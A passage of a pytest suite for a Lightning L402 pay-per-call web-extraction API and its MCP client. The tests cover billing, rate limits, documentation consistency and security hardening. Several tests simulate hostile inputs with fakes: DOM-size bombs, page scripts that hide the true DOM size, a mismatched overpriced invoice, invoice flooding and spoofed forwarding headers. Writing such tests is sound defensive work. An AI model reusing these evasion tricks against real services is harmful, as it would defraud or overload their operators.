        failed = client.post("/v1/render-extract", json=payload, headers=auth_headers(challenge))
        assert failed.status_code == 502
        assert failed.json()["error"] == "upstream_too_large"
        assert db_rows(tmp_path / "free", "SELECT * FROM free_calls WHERE status = 'used'") == []
        assert app.state.store.total_sats == 0
        assert harness.content_calls == 0
        assert harness.closed_context is True
        dom_bomb[0] = False
        ok = client.post("/v1/render-extract", json=payload, headers=auth_headers(challenge))
        assert ok.status_code == 200, ok.text
        assert ok.headers["x-l402-paid-sats"] == "35"
        assert app.state.store.total_sats == 35
        assert harness.content_calls == 1
    assert harness.exited is True and harness.closed_browser is True

    # Prepaid credit: failed DOM-bomb render leaves the balance untouched.
    dom_bomb[0] = True
    app2, harness2 = setup(tmp_path / "prepaid")
    with TestClient(app2) as client:
        topup_challenge = request_challenge(client, "/v1/topup", {"amount_sats": 100})
        activated = client.post(
            "/v1/topup", json={"amount_sats": 100}, headers=auth_headers(topup_challenge)
        )
        assert activated.status_code == 200 and activated.json()["balance_sats"] == 100
        payment_id = macaroon_payment_id(topup_challenge)
        failed = client.post("/v1/render-extract", json=payload, headers=auth_headers(topup_challenge))
        assert failed.status_code == 502 and failed.json()["error"] == "upstream_too_large"
        assert app2.state.store.prepaid_balance(payment_id) == 100
        assert harness2.content_calls == 0
        dom_bomb[0] = False
        ok = client.post("/v1/render-extract", json=payload, headers=auth_headers(topup_challenge))
        assert ok.status_code == 200, ok.text
        assert ok.headers["x-l402-balance-remaining"] == "65"
        assert app2.state.store.prepaid_balance(payment_id) == 65
        assert harness2.content_calls == 1

    # Single-use token: DOM-bomb abort releases the token; retry succeeds and charges once.
    dom_bomb[0] = True
    app3, harness3 = setup(tmp_path / "single", free_calls=0)
    with TestClient(app3) as client:
        single_challenge = request_challenge(client, "/v1/render-extract", payload)
        failed_single = client.post(
            "/v1/render-extract", json=payload, headers=auth_headers(single_challenge)
        )
        assert failed_single.status_code == 502 and failed_single.json()["error"] == "upstream_too_large"
        assert app3.state.store.total_sats == 0
        assert harness3.content_calls == 0
        dom_bomb[0] = False
        ok = client.post(
            "/v1/render-extract", json=payload, headers=auth_headers(single_challenge)
        )
        assert ok.status_code == 200, ok.text
        assert app3.state.store.total_sats == 35
        assert harness3.content_calls == 1


async def test_renderer_trusted_isolated_dom_guard_blocks_tampering_and_multibyte_bombs(tmp_path: Path) -> None:
    table = {"public.test": ["93.184.216.34"]}
    limit = 65_536
    expected_main_js = "document.documentElement ? document.documentElement.outerHTML.length : 0"
    for config in (
        # Page JS shadowed outerHTML so the main-world evaluate reports 0; isolated CDP sees the real DOM.
        {"html": JS_RENDERED_HTML, "dom_size": 0, "enable_cdp": True, "cdp_dom_bytes": 500_000},
        # UTF-16 .length is under the cap but real UTF-8 bytes exceed it.
        {"html": JS_RENDERED_HTML, "dom_size": 10, "enable_cdp": True, "cdp_dom_bytes": limit + 1},
    ):
        harness = FakePlaywrightHarness(config)
        renderer = PlaywrightRenderer(
            make_settings(tmp_path, render_max_html_bytes=limit),
            make_resolver({}, mutable=table),
            playwright_factory=harness.factory,
        )
        try:
            with pytest.raises(UpstreamTooLargeError):
                await renderer.render("https://public.test/app")
            assert harness.evaluate_calls == 0 and harness.evaluated_expressions == []
            assert len(harness.isolated_expressions) == 1
            assert "outerHTML" in harness.isolated_expressions[0]
            assert harness.cdp_detached == 1
            methods = [method for method, _params in harness.cdp_commands]
            assert methods == ["Page.getFrameTree", "Page.createIsolatedWorld", "Runtime.evaluate"]
            assert harness.content_calls == 0
            assert len(harness.contexts) == 1 and harness.contexts[0].closed is True
        finally:
            await renderer.close()

    # Both measurements exactly at the limit are accepted and reach content() once.
    boundary = FakePlaywrightHarness(
        {"html": JS_RENDERED_HTML, "dom_size": limit, "enable_cdp": True, "cdp_dom_bytes": limit}
    )
    boundary_renderer = PlaywrightRenderer(
        make_settings(tmp_path, render_max_html_bytes=limit),
        make_resolver({}, mutable=table),
        playwright_factory=boundary.factory,
    )
    try:
        page = await boundary_renderer.render("https://public.test/app")
        assert page.status_code == 200
        assert boundary.evaluate_calls == 0 and boundary.content_calls == 1
        assert len(boundary.isolated_expressions) == 1 and boundary.cdp_detached == 1
        assert boundary.contexts[0].closed is True
    finally:
        await boundary_renderer.close()

    # With CDP available, measurement errors fail closed without calling content().
    for config in (
        {"html": JS_RENDERED_HTML, "enable_cdp": True, "cdp_exception": True},
        {"html": JS_RENDERED_HTML, "enable_cdp": True, "cdp_send_error": OSError("cdp gone")},
        {"html": JS_RENDERED_HTML, "enable_cdp": True, "cdp_session_error": RuntimeError("no cdp")},
    ):
        harness = FakePlaywrightHarness(config)
        renderer = PlaywrightRenderer(
            make_settings(tmp_path, render_max_html_bytes=limit),
            make_resolver({}, mutable=table),
            playwright_factory=harness.factory,
        )
        try:
            with pytest.raises(RenderError):
                await renderer.render("https://public.test/app")
            assert harness.evaluate_calls == 0 and harness.content_calls == 0
            assert harness.contexts[0].closed is True
        finally:
            await renderer.close()


async def test_mcp_demo_preimage_cannot_bypass_real_invoice_verification() -> None:
    payer_calls: list[str] = []

    async def payer(invoice: str) -> str:
        payer_calls.append(invoice)
        return TEST_PREIMAGE

    for extra in (
        {"demo_mode": False, "demo_preimage": TEST_PREIMAGE},
        {"demo_preimage": TEST_PREIMAGE},
    ):
        def handler(request: httpx.Request, extra: dict[str, Any] = extra) -> httpx.Response:
            if "authorization" not in request.headers:
                return httpx.Response(
                    402,
                    json={
                        "error": "payment_required",
                        "reason": "missing_authorization",
                        "macaroon": "MACAROON",
                        "invoice": INVOICE_50000,  # 50,000 sats, but advertised price is 5
                        "price_sats": 5,
                        **extra,
                    },
                    headers={"WWW-Authenticate": f'L402 macaroon="MACAROON", invoice="{INVOICE_50000}"'},
                )
            return httpx.Response(200, json={"should_not_be_reached": True})

        client = mcp_server.L402Client(
            base_url="https://api.example.test",
            transport=httpx.MockTransport(handler),
            demo_preimage="",
            nwc_url="",
            max_price_sats=100,
            max_session_sats=500,
            invoice_payer=payer,
        )
        with pytest.raises(mcp_server.PaymentRequiredError) as exc:
            await client.post_paid("/v1/extract-metadata", {"url": "https://example.com/page"})
        assert "does not match" in str(exc.value)
        assert client.session_spent_sats == 0 and client.session_tracker.reserved_sats == 0
    assert payer_calls == []


def test_v112_docs_and_metadata_document_session_cap_and_hardening(tmp_path: Path) -> None:
    from app.discovery import build_mcp_manifest

    root = PROJECT_ROOT
    server = json.loads((root / "server.json").read_text(encoding="utf-8"))
    assert server["version"] == "1.3.0"
    publisher_meta = server["_meta"]["io.modelcontextprotocol.registry/publisher-provided"]
    env_docs = {item["name"]: item for item in publisher_meta["environmentVariables"]}
    assert "L402_MCP_MAX_SESSION_SATS" in env_docs
    assert env_docs["L402_MCP_MAX_SESSION_SATS"]["default"] == "500"

    smithery = (root / "smithery.yaml").read_text(encoding="utf-8")
    assert "maxSessionSats:" in smithery
    assert "L402_MCP_MAX_SESSION_SATS: String(config.maxSessionSats ?? 500)" in smithery
    assert "maxSessionSats: 500" in smithery

    env_example = (root / ".env.example").read_text(encoding="utf-8")
    assert "L402_MCP_MAX_SESSION_SATS=500" in env_example

    readme = (root / "README.md").read_text(encoding="utf-8")
    for needle in (
        "L402_MCP_MAX_SESSION_SATS",
        "SCMP_ACT_ERRNO",
        "BOLT-11",
        "page.content()",
        "5,000 sats",
        "/topup",
        "/economics",
        "/terms",
        "badge/sustainability.svg",
        "uvx --from git+https://github.com/satsforge-labs/satsforge-l402-api@v1.3.0 satsforge-mcp",
        "PAID_PER_DOMAIN_HOURLY_LIMIT",
        "ALERT_WEBHOOK_URL",
    ):
        assert needle in readme, needle
    assert 160 <= len(readme.splitlines()) <= 280

    changelog = (root / "CHANGELOG.md").read_text(encoding="utf-8")
    assert "## [1.1.4]" in changelog and "## [1.1.3]" in changelog and "## [1.1.2]" in changelog
    for needle in ("L402_MCP_MAX_SESSION_SATS", "SCMP_ACT_ERRNO", "BOLT-11", "CONNECT", "hmac.compare_digest"):
        assert needle in changelog, needle

    security = (root / "SECURITY.md").read_text(encoding="utf-8")
    assert 45 <= len(security.splitlines()) <= 75
    assert "https://github.com/satsforge-labs/satsforge-l402-api/issues" in security
    assert "SECURITY.md" not in readme  # README stays under the line budget
    repository_llms = (root / "llms.txt").read_text(encoding="utf-8")
    assert "Version: 1.3.0" in repository_llms
    assert "5,500" in repository_llms and "1,100 metadata calls" in repository_llms
    assert "Authorization: L402 <macaroon>:<preimage>" in repository_llms
    for needle in ("https://satsforge.tail55ceab.ts.net/topup", "https://satsforge.tail55ceab.ts.net/economics", "https://satsforge.tail55ceab.ts.net/terms"):
        assert needle in repository_llms

    manifest = build_mcp_manifest(make_settings(tmp_path))
    assert manifest["server"]["env"]["L402_MCP_MAX_SESSION_SATS"] == "500"
    assert "L402_MCP_MAX_SESSION_SATS" in manifest["server"]["optional_env"]


# ---------------------------------------------------------------------------
# v1.1.3 hardening and product tests
# ---------------------------------------------------------------------------


def test_v113_invoice_flooding_sixty_requests_create_at_most_three_invoices(tmp_path: Path) -> None:
    settings = make_settings(
        tmp_path,
        free_calls_per_window=0,
        max_open_invoices_per_ip=3,
        max_invoices_per_ip_per_hour=6,
        max_invoices_global_per_hour=30,
    )
    backend = FakeLightningBackend()
    app = make_app(settings, lightning_backend=backend, fetcher=FakeFetcher(), auditor=FakeAuditor(), renderer=FakeRenderer())
    variants = [
        ("/v1/topup", {"amount_sats": 5000}),
        ("/v1/topup", {"amount_sats": 500}),
        ("/v1/topup", {"amount_sats": 100}),
        ("/v1/clean-markdown", {"url": "https://example.com/article"}),
        ("/v1/extract-metadata", {"url": "https://example.com/article"}),
        ("/v1/dns-ssl-audit", {"domain": "example.com"}),
        ("/v1/web-search", {"query": "l402"}),
        ("/v1/render-extract", {"url": "https://example.com/app"}),
    ]
    with TestClient(app) as client:
        statuses: list[int] = []
        first_by_request: dict[tuple[str, int], dict[str, Any]] = {}
        for index in range(60):
            path, payload = variants[index % len(variants)]
            response = client.post(path, json=payload)
            statuses.append(response.status_code)
            assert response.status_code in (402, 429), (index, path, response.text)
            if response.status_code == 402:
                data = response.json()
                key = (path, int(payload.get("amount_sats", 0)))
                assert key not in first_by_request
                first_by_request[key] = data
        assert len(backend.invoices) == 3
        assert len(first_by_request) == 3
        assert len({data["macaroon"] for data in first_by_request.values()}) == 3
        assert statuses.count(402) == 3 and statuses.count(429) == 57

        # Expire/consume the open challenges; the per-IP hourly cap of 6 still applies.
        with sqlite3.connect(str(tmp_path / "api_state.db")) as conn:
            conn.execute("UPDATE challenges SET status = 'consumed', invoice_expires_at = 1")
            conn.commit()
        for path, payload in variants[:3]:
            response = client.post(path, json=payload)
            assert response.status_code == 402, response.text
        assert len(backend.invoices) == 6
        with sqlite3.connect(str(tmp_path / "api_state.db")) as conn:
            conn.execute("UPDATE challenges SET status = 'consumed', invoice_expires_at = 1")
            conn.commit()
        limited = client.post("/v1/topup", json={"amount_sats": 5000})
        assert limited.status_code == 429
        assert 1 <= int(limited.headers["retry-after"]) <= 3600
        assert limited.json()["error"] == "invoice_rate_limited"
        assert len(backend.invoices) == 6


def test_v113_invoice_quota_boundaries_global_cap_and_transient_cleanup(tmp_path: Path) -> None:
    clock = [1_700_000_000.0]
    db_path = tmp_path / "quota.db"
    store = StateStore(
        db_path,
        clock=lambda: clock[0],
        free_calls_per_window=2,
        free_tier_window_seconds=3600,
        free_global_daily_limit=100,
        free_domain_hourly_limit=0,
        invoice_global_burst=3,
        invoice_global_refill_per_hour=60.0,
        invoice_paying_reserve_fraction=0.0,
    )
    store.initialize()

    def add_challenge(ip: str, index: int, ttl: int = 300) -> None:
        now = int(clock[0])
        store.save_challenge(
            {
                "payment_id": uuid.uuid4().hex,
                "client_ip": ip,
                "endpoint": "/v1/clean-markdown",
                "amount_sats": 10,
                "kind": "single",
                "macaroon": f"m{index}",
                "invoice": f"i{index}",
                "payment_hash": f"{index:064x}",
                "expires_at": now + ttl,
                "invoice_expires_at": now + ttl,
            }
        )

    try:
        add_challenge("203.0.113.5", 1)
        add_challenge("203.0.113.5", 2)
        allowed, _retry = store.invoice_quota("203.0.113.5")
        assert allowed is True  # 2 open: the third invoice is still allowed
        add_challenge("203.0.113.5", 3)
        allowed, retry = store.invoice_quota("203.0.113.5")
        assert allowed is False and 1 <= retry <= 300

        # After invoice expiry the open cap frees up, but the hourly counter still counts
        # all six challenges created within the hour.
        clock[0] += 301
        allowed, _ = store.invoice_quota("203.0.113.5")
        assert allowed is True
        for index in range(4, 7):
            add_challenge("203.0.113.5", index)
        allowed, retry = store.invoice_quota("203.0.113.5")
        assert allowed is False and 1 <= retry <= 3600

        # A token bucket bounds new pending invoices globally: burst 3, refill 1/min.
        for index in range(3):
            slot = store.reserve_invoice_slot(
                f"198.51.{index + 100}.{index + 1}", "/v1/clean-markdown", 10, "single", max_open=3, max_per_ip_hour=6
            )
            assert slot.allowed is True and slot.pending_id is not None
        denied = store.reserve_invoice_slot(
            "192.0.2.99", "/v1/clean-markdown", 10, "single", max_open=3, max_per_ip_hour=6
        )
        assert denied.allowed is False and 1 <= denied.retry_after <= 60
        clock[0] += 61
        refilled = store.reserve_invoice_slot(
            "192.0.2.99", "/v1/clean-markdown", 10, "single", max_open=3, max_per_ip_hour=6
        )
        assert refilled.allowed is True

        # Transient IP-bearing rows are deleted after their windows.
        reservation = store.reserve_free_call("203.0.113.5", "/v1/clean-markdown", "example.com")
        assert reservation is not None
        store.commit_free_call(reservation.reservation_id)
        clock[0] += 3601
        store.cleanup_transient_data()
        conn = sqlite3.connect(str(db_path))
        try:
            assert conn.execute("SELECT COUNT(*) FROM challenges").fetchone()[0] == 0
        finally:
            conn.close()
        ephemeral = sqlite3.connect(str(tmp_path / "ephemeral.db"))
        try:
            assert ephemeral.execute("SELECT COUNT(*) FROM free_calls").fetchone()[0] == 0
        finally:
            ephemeral.close()
    finally:
        store.close()


def test_v113_free_tier_domain_render_ua_global_and_indexes(tmp_path: Path) -> None:
    # Per-target-domain limit: 3 free calls per hour, then a different domain is free.
    settings = make_free_settings(tmp_path / "domain", free_domain_hourly_limit=3)
    app = make_app(settings, fetcher=FakeFetcher(), auditor=FakeAuditor())
    with TestClient(app) as client:
        for index in range(3):
            response = client.post("/v1/clean-markdown", json={"url": "https://example.com/article"})
            assert response.status_code == 200, response.text
            assert response.headers["x-free-calls-remaining"] == str(4 - index)
        blocked = client.post("/v1/clean-markdown", json={"url": "https://example.com/other"})
        assert blocked.status_code == 402 and blocked.json()["reason"] == "free_tier_exhausted"
        other_domain = client.post("/v1/clean-markdown", json={"url": "https://other.example/article"})
        assert other_domain.status_code == 200, other_domain.text

    # Render is always paid even when a legacy FREE_RENDER_DAILY_LIMIT is configured.
    render_settings = make_free_settings(tmp_path / "render", free_render_daily_limit=1)
    render_app = make_app(
        render_settings, fetcher=RoutingFetcher(), renderer=FakeRenderer(), auditor=FakeAuditor()
    )
    with TestClient(render_app) as client:
        first = client.post("/v1/render-extract", json={"url": "https://example.com/app"})
        assert first.status_code == 402 and first.json()["reason"] == "missing_authorization"
        assert "x-free-calls-remaining" not in first.headers
        second = client.post("/v1/render-extract", json={"url": "https://example.com/app"})
        assert second.status_code == 402 and second.json()["reason"] == "missing_authorization"
        light = client.post("/v1/web-search", json={"query": "l402", "max_results": 2})
        assert light.status_code == 200, light.text
        assert light.headers["x-free-calls-limit"] == "5"
        assert light.headers["x-free-calls-remaining"] == "4"

    # Empty and default scripting User-Agents skip the free tier and get 402 directly.
    ua_settings = make_free_settings(
        tmp_path / "ua",
        max_open_invoices_per_ip=10,
        max_open_invoices_per_network=10,
        unpaid_max_open_invoices_per_network=100,
        unpaid_max_invoices_per_network_per_hour=100,
    )
    ua_app = make_app(ua_settings, fetcher=FakeFetcher(), auditor=FakeAuditor())
    with TestClient(ua_app) as client:
        for user_agent in ("", "curl/8.5.0", "python-requests/2.32.3", "go-http-client/1.1", "Wget/1.21.4", "CURL/8.0"):
            response = client.post(
                "/v1/clean-markdown",
                json={"url": "https://example.com/article"},
                headers={"User-Agent": user_agent},
            )
            assert response.status_code == 402, (user_agent, response.text)
            assert response.json()["reason"] == "missing_authorization"
            assert "x-free-calls-remaining" not in response.headers
        allowed = client.post(
            "/v1/clean-markdown",
            json={"url": "https://example.com/article"},
            headers={"User-Agent": "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36"},
        )
        assert allowed.status_code == 200, allowed.text
        assert allowed.headers["x-free-calls-remaining"] == "4"

    # Global daily cap, web-search daily cap, per-domain cap across IPs and cleanup indexes.
    store = StateStore(
        tmp_path / "limits.db",
        free_calls_per_window=1000,
        free_tier_window_seconds=86_400,
        free_global_daily_limit=4,
        free_web_search_daily_limit=2,
        free_domain_hourly_limit=1,
    )
    store.initialize()
    try:
        assert store.reserve_free_call("203.0.113.1", "/v1/web-search", "") is not None
        assert store.reserve_free_call("203.0.113.2", "/v1/web-search", "") is not None
        assert store.reserve_free_call("203.0.113.3", "/v1/web-search", "") is None  # 2/day web-search cap
        assert store.reserve_free_call("203.0.113.4", "/v1/clean-markdown", "example.com") is not None
        assert store.reserve_free_call("203.0.113.5", "/v1/clean-markdown", "example.com") is None  # 1/h/domain
        assert store.reserve_free_call("203.0.113.6", "/v1/clean-markdown", "other.example") is not None
        assert store.reserve_free_call("203.0.113.7", "/v1/clean-markdown", "third.example") is None  # global 4/day
    finally:
        store.close()
    conn = sqlite3.connect(str(tmp_path / "ephemeral.db"))
    try:
        index_sql = " ".join(
            str(row[0] or "") for row in conn.execute("SELECT sql FROM sqlite_master WHERE type='index' AND tbl_name='free_calls'").fetchall()
        )
        assert "(status, used_at)" in index_sql
        assert "(status, created_at)" in index_sql
    finally:
        conn.close()


def test_v113_tailscale_hop_ip_extraction_and_hsts(tmp_path: Path) -> None:
    # Tailscale CGNAT hops are used by default unless explicit opt-in skips them.
    xff = "203.0.113.77, 100.64.0.10"
    docker_peer = {"type": "http", "headers": [(b"x-forwarded-for", xff.encode())], "client": ("172.18.0.2", 1234)}
    assert get_client_ip(docker_peer, True) == "172.18.0.2"
    assert get_client_ip(docker_peer, True, trusted_proxy_ips="172.18.0.0/16") == "100.64.0.10"
    assert get_client_ip(
        docker_peer, True, trusted_proxy_ips="172.18.0.0/16", trust_tailscale_proxy_hops=True
    ) == "203.0.113.77"
    loopback_peer = {"type": "http", "headers": [(b"x-forwarded-for", xff.encode())], "client": ("127.0.0.1", 1234)}
    assert get_client_ip(loopback_peer, True) == "100.64.0.10"
    assert get_client_ip(loopback_peer, True, trust_tailscale_proxy_hops=True) == "203.0.113.77"
    # Repeated Tailscale hops are skipped from the right only with explicit opt-in.
    multi_peer = {
        "type": "http",
        "headers": [(b"x-forwarded-for", b"198.51.100.55, 100.64.0.2, [100.64.0.3]:443")],
        "client": ("172.18.0.5", 1234),
    }
    assert get_client_ip(multi_peer, True) == "172.18.0.5"
    assert get_client_ip(multi_peer, True, trusted_proxy_ips="172.18.0.0/16") == "100.64.0.3"
    assert get_client_ip(
        multi_peer, True, trusted_proxy_ips="172.18.0.0/16", trust_tailscale_proxy_hops=True
    ) == "198.51.100.55"
    # A public direct peer cannot spoof X-Forwarded-For or a Tailscale hop.
    public_peer = {"type": "http", "headers": [(b"x-forwarded-for", xff.encode())], "client": ("198.51.100.9", 1234)}
    assert get_client_ip(public_peer, True) == "198.51.100.9"
    # A direct Tailscale peer is not a local proxy, so headers are ignored and the
    # address stays in the shared CGNAT bucket (no spoofing of a public client).
    tailscale_peer = {"type": "http", "headers": [(b"x-forwarded-for", b"203.0.113.5")], "client": ("100.64.0.10", 1234)}
    assert get_client_ip(tailscale_peer, True) == "100.64.0.10"
    # Trust must be explicitly enabled.
    assert get_client_ip(docker_peer, False) == "172.18.0.2"

    # HSTS is present on HTTPS deployments and HTTPS-forwarded requests only.
    http_settings = make_settings(tmp_path / "http", public_base_url="http://api.example.test")
    http_app = make_app(http_settings, fetcher=FakeFetcher(), auditor=FakeAuditor())
    with TestClient(http_app) as client:
        plain = client.get("/healthz")
        assert plain.status_code == 200
        assert "strict-transport-security" not in plain.headers
        forwarded = client.get("/healthz", headers={"X-Forwarded-Proto": "https"})
        assert forwarded.headers["strict-transport-security"] == "max-age=63072000; includeSubDomains; preload"
        assert "strict-transport-security" not in client.get("/topup").headers
    https_settings = make_settings(tmp_path / "https")
    https_app = make_app(https_settings, fetcher=FakeFetcher(), auditor=FakeAuditor())
    with TestClient(https_app) as client:
        for path in ("/", "/healthz", "/topup", "/about", "/economics", "/terms", "/privacy", "/legal"):
            response = client.get(path)
            assert response.status_code == 200, path
            assert response.headers["strict-transport-security"] == "max-age=63072000; includeSubDomains; preload"


def test_v113_qr_encoder_topup_page_and_status_routes(tmp_path: Path) -> None:
    from app.qr import _format_bits, _version_bits, encode_qr_matrix, invoice_qr_svg

    # Known ISO/IEC 18004 format bits for level L mask 0 and version 7 info bits.
    assert _format_bits(0) == 0b111011111000100
    assert _version_bits(7) == 0b000111110010010100
    matrix = encode_qr_matrix("HELLO WORLD")
    assert len(matrix) == 21 and all(len(row) == 21 for row in matrix)
    # Timing modules at (6,8) and (8,6) are dark and must not be overwritten.
    assert matrix[6][8] is True and matrix[8][6] is True
    assert encode_qr_matrix("A" * 150)[0][0] is True  # finder corner
    with pytest.raises(ValueError):
        encode_qr_matrix("lowercase")
    with pytest.raises(ValueError):
        encode_qr_matrix("A" * 2000)
    with pytest.raises(ValueError):
        encode_qr_matrix("")
    # Version 7+ alignment patterns on a timing row are drawn per the specification.
    version7 = encode_qr_matrix("A" * 220)
    assert len(version7) == 45

    invoice = encode_bolt11("lnbc150n", [((index * 7 + 3) % 32) for index in range(120)])
    svg = invoice_qr_svg(invoice)
    assert svg.startswith("<svg ") and "aria-label=\"Lightning invoice QR code\"" in svg
    assert "<script" not in svg and "href=" not in svg
    with pytest.raises(ValueError):
        invoice_qr_svg(invoice[:-1] + ("q" if invoice[-1] != "q" else "p"))

    settings = make_settings(tmp_path / "topup", free_calls_per_window=0)
    app = make_app(settings, fetcher=FakeFetcher(), auditor=FakeAuditor())
    with TestClient(app) as client:
        page = client.get("/topup")
        assert page.status_code == 200
        assert page.headers["content-type"].startswith("text/html")
        assert "default-src 'none'" in page.headers["content-security-policy"]
        body = page.text
        positions = [body.index(f'data-amount="{amount}"') for amount in (100, 500, 5000)]
        assert positions == sorted(positions)
        assert "Recommended" in body and "5,000-sat Recommended Bundle" in body
        assert "1,100 metadata calls" in body
        assert "157 JS renders" in body
        assert "<script src" not in body and "<link rel=\"stylesheet\"" not in body
        assert body.count("<link ") == 1 and 'rel="canonical"' in body
        visible = re.sub(
            r"<(?:script|style)\b.*?</(?:script|style)>",
            "",
            body,
            flags=re.DOTALL | re.IGNORECASE,
        )
        assert "{{" not in visible and "}}" not in visible
        head = client.head("/topup")
        assert head.status_code == 200 and head.content == b""

        unknown_qr = client.get("/topup/qr.svg", params={"invoice": invoice})
        assert unknown_qr.status_code == 404
        bad_qr = client.get("/topup/qr.svg", params={"invoice": "lnbc150n1notvalid"})
        assert bad_qr.status_code == 400
        assert client.get("/topup/qr.svg", params={"invoice": "demo-invoice-5000sats-x"}).status_code == 400
        now_epoch = int(datetime.now(timezone.utc).timestamp())
        assert app.state.store.save_challenge(
            {
                "payment_id": "qr-active",
                "client_ip": "203.0.113.9",
                "endpoint": "/v1/topup",
                "amount_sats": 100,
                "kind": "prepaid",
                "macaroon": "m",
                "invoice": invoice,
                "payment_hash": hashlib.sha256(b"qr-active").hexdigest(),
                "expires_at": now_epoch + 300,
                "invoice_expires_at": now_epoch + 300,
                "provider": "fake",
            },
            max_open=10,
            max_open_network=10,
            max_open_prefix=10,
            max_prefix_per_hour=100,
        ) is True
        qr = client.get("/topup/qr.svg", params={"invoice": invoice})
        assert qr.status_code == 200, qr.text
        assert qr.headers["content-type"].startswith("image/svg+xml")
        assert qr.text.startswith("<svg ")

        payment_hash = hashlib.sha256(bytes.fromhex(TEST_PREIMAGE)).hexdigest()
        unknown_hash = client.get("/topup/status", params={"payment_hash": payment_hash})
        assert unknown_hash.status_code == 404
        assert client.get("/topup/status", params={"payment_hash": "not-hex"}).status_code == 400
        unknown = client.get("/topup/status", params={"payment_hash": "ab" * 32})
        assert unknown.status_code == 404
        challenge = request_challenge(client, "/v1/clean-markdown", {"url": "https://example.com/article"})
        status = client.get("/topup/status", params={"payment_hash": challenge["payment_hash"]})
        assert status.status_code == 200 and status.json()["paid"] is True


def test_v113_funnel_economics_legal_and_discovery_consistency(tmp_path: Path) -> None:
    clock = [datetime(2026, 12, 22, 12, 0, tzinfo=timezone.utc).timestamp()]
    settings = make_settings(tmp_path, free_calls_per_window=1, free_render_daily_limit=1)
    backend = FakeLightningBackend()
    app = make_app(
        settings,
        lightning_backend=backend,
        fetcher=FakeFetcher(),
        auditor=FakeAuditor(),
        renderer=FakeRenderer(),
        now_fn=lambda: clock[0],
    )
    expected_prices = {
        "/v1/clean-markdown": 10,
        "/v1/extract-metadata": 5,
        "/v1/dns-ssl-audit": 15,
        "/v1/web-search": 20,
        "/v1/render-extract": 35,
        "/v1/pdf-to-markdown": 10,
        "/v1/site-report": 50,
        "/v1/screenshot-pdf": 50,
        "/v1/webhook-box": 20,
        "/v1/fix-lookup": 10,
        "/v1/agent-reputation": 10,
        "/v1/vault/put": 5,
        "/v1/pipeline": 75,
        "/v1/watch": 50,
        "/v1/batch-markdown": 40,
        "/v1/report/share": 15,
        "/v1/structured-extract": 25,
        "/v1/diff": 20,
        "/v1/diff-monitor": 20,
        "/v1/llms-audit": 30,
        "/v1/attestation/diff": 20,
        "/v1/fact-verify": 25,
        "/v1/llms-generate": 40,
        "/v1/site-map-extract": 60,
        "/v1/price-watch": 30,
        "/v1/workflow": 20,
        "/v1/table-extract": 20,
    }
    hero = topup_hero_bundle()
    assert hero["amount_sats"] == 5000
    assert hero["calls"] == {
        spec.mcp_tool: topup_credited_sats(hero["amount_sats"]) // spec.price_sats
        for spec in sorted(ENDPOINTS, key=lambda s: (s.price_sats, s.id))
    }
    payload = {"url": "https://example.com/article"}
    with TestClient(app) as client:
        # One free call, one 402 challenge, a top-up, an activation and a paid call.
        free = client.post("/v1/clean-markdown", json=payload)
        assert free.status_code == 200 and free.headers["x-free-calls-remaining"] == "0"
        challenged = client.post("/v1/clean-markdown", json=payload)
        assert challenged.status_code == 402
        assert challenged.json()["topup"]["hero_bundle"] == hero
        topup = request_challenge(client, "/v1/topup", {"amount_sats": 5000})
        activated = client.post("/v1/topup", json={"amount_sats": 5000}, headers=auth_headers(topup))
        assert activated.status_code == 200 and activated.json()["balance_sats"] == 5500
        paid = client.post("/v1/clean-markdown", json=payload, headers=auth_headers(topup))
        assert paid.status_code == 200 and paid.headers["x-l402-balance-remaining"] == "5490"

        report = app.state.store.funnel_report()
        assert report["goal_eur"] == 15.0
        assert report["goal_purpose"] == "infrastructure self-sustenance threshold (VPS + domain)"
        assert report["total_sats"] == 5000 and report["revenue_per_endpoint"]["/v1/topup"]["sats"] == 5000
        assert report["today"]["date"] == "2026-12-22"
        assert report["totals"]["free_calls"]["/v1/clean-markdown"] == 1
        assert report["totals"]["challenges_402"]["/v1/clean-markdown"] == 1
        assert report["totals"]["topup_invoices_created"] == 1
        assert report["totals"]["topup_activations"] == 1
        assert report["totals"]["paid_calls"]["/v1/topup"] == 1
        assert report["totals"]["paid_calls"]["/v1/clean-markdown"] == 1
        assert report["distance_to_goal_eur"] > 0
        # The aggregate metrics table has no IP or user identifier columns.
        columns = [row["name"] for row in db_rows(tmp_path, "PRAGMA table_info(daily_metrics)")]
        assert columns == ["day", "metric", "endpoint", "count"]
        assert all("ip" not in column.lower() for column in columns)

        root = client.get("/").json()
        assert root["version"] == "1.3.0"
        assert root["prepaid_topup"]["hero_bundle"] == hero
        assert root["public_stats"]["total_sats"] == 5000
        assert root["public_stats"]["free_calls_total"] == 1
        assert root["public_stats"]["challenges_402_total"] == 2
        assert root["public_stats"]["paid_calls_total"] == 2
        assert root["public_stats"]["goal_purpose"] == report["goal_purpose"]

        pricing = client.get("/pricing").json()
        assert {item["path"]: item["price_sats"] for item in pricing["endpoints"]} == expected_prices
        assert pricing["prepaid_topup"]["hero_bundle"] == hero
        assert pricing["prepaid_topup"]["amounts_sats"] == [5000, 500, 100]
        assert pricing["prepaid_topup"]["recommended_sats"] == 5000

        payment_discovery = client.get("/.well-known/l402.json").json()
        assert payment_discovery["version"] == "1.3.0"
        assert {item["path"]: item["price_sats"] for item in payment_discovery["endpoints"]} == expected_prices
        assert payment_discovery["prepaid_topup"]["hero_bundle"] == hero
        assert payment_discovery["discovery"]["topup_page"] == f"{PUBLIC_BASE}/topup"

        plugin = client.get("/.well-known/ai-plugin.json").json()
        assert plugin["x-l402"]["prices_sats"] == expected_prices
        assert plugin["x-l402"]["prepaid"]["amounts_sats"] == [5000, 500, 100]
        assert plugin["x-l402"]["prepaid"]["hero_bundle"] == hero
        assert "Every paid endpoint requires L402" in plugin["auth"]["description"]
        assert "no authentication" not in plugin["description_for_model"].lower()
        assert "without authentication" not in plugin["description_for_model"].lower()

        manifest = client.get("/.well-known/mcp.json").json()
        assert manifest == client.get("/mcp.json").json() == client.get("/.mcp.json").json()
        assert manifest["version"] == "1.3.0"
        assert {tool["name"]: tool["price_sats"] for tool in manifest["tools"]} == {
            "clean_markdown": 10,
            "extract_metadata": 5,
            "dns_ssl_audit": 15,
            "web_search": 20,
            "render_extract": 35,
            "pdf_to_markdown": 10,
            "pipeline": 75,
            "watch": 50,
            "batch_markdown": 40,
            "report_share": 15,
            "site_report": 50,
            "screenshot_pdf": 50,
            "webhook_box": 20,
            "fix_lookup": 10,
            "agent_reputation": 10,
            "vault_put": 5,
            "structured_extract": 25,
            "semantic_diff": 20,
            "diff_monitor": 20,
